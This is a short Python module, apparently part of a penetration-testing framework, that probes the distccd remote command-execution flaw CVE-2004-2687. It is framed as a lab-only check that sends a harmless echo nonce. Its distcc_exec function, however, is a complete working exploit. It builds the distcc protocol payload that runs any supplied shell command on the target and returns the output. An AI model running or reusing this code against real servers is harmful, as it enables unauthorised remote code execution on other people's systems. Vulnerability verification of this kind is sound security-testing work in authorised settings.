"""Bounded distccd command-execution probe (CVE-2004-2687), lab only.

Claim only: runs a benign echo nonce through the distcc protocol.
"""
from __future__ import annotations

import secrets
import socket

from core.knowledge_base.models import AttackStep, Evidence


def distcc_exec(host: str, command: str, port: int = 3632, timeout: float = 8.0) -> bytes:
    args = ["sh", "-c", command, "#", "-c", "main.c", "-o", "main.o"]
    payload = b"DIST00000001"
    payload += b"ARGC" + f"{len(args):08x}".encode()
    for arg in args:
        payload += b"ARGV" + f"{len(arg):08x}".encode() + arg.encode()
    payload += b"DOTI0000000a" + b"0123456789"
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(payload)
        chunks = []
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                chunks.append(chunk)
                if b"DOTO" in b"".join(chunks):
                    break
        except socket.timeout:
            pass
    return b"".join(chunks)


class DistccAdapter:
    name = "distcc_probe"

    def __init__(self, port: int = 3632, exec_fn=distcc_exec) -> None:
        self.port = port
        self.exec_fn = exec_fn

    def run(self, step: AttackStep) -> Evidence:
        nonce = f"aegis-{secrets.token_hex(4)}"
        try:
            out = self.exec_fn(step.target, f"echo {nonce}", self.port)
        except OSError as exc:
            return Evidence(kind="distcc_claim",
                            summary=f"distccd unreachable: {exc}",
                            source=self.name)
        observed = nonce.encode() in out
        return Evidence(
            kind="distcc_claim",
            summary=("echo nonce observed via distccd command execution"
                     if observed else "echo nonce not observed via distccd"),
            source=self.name,
        )
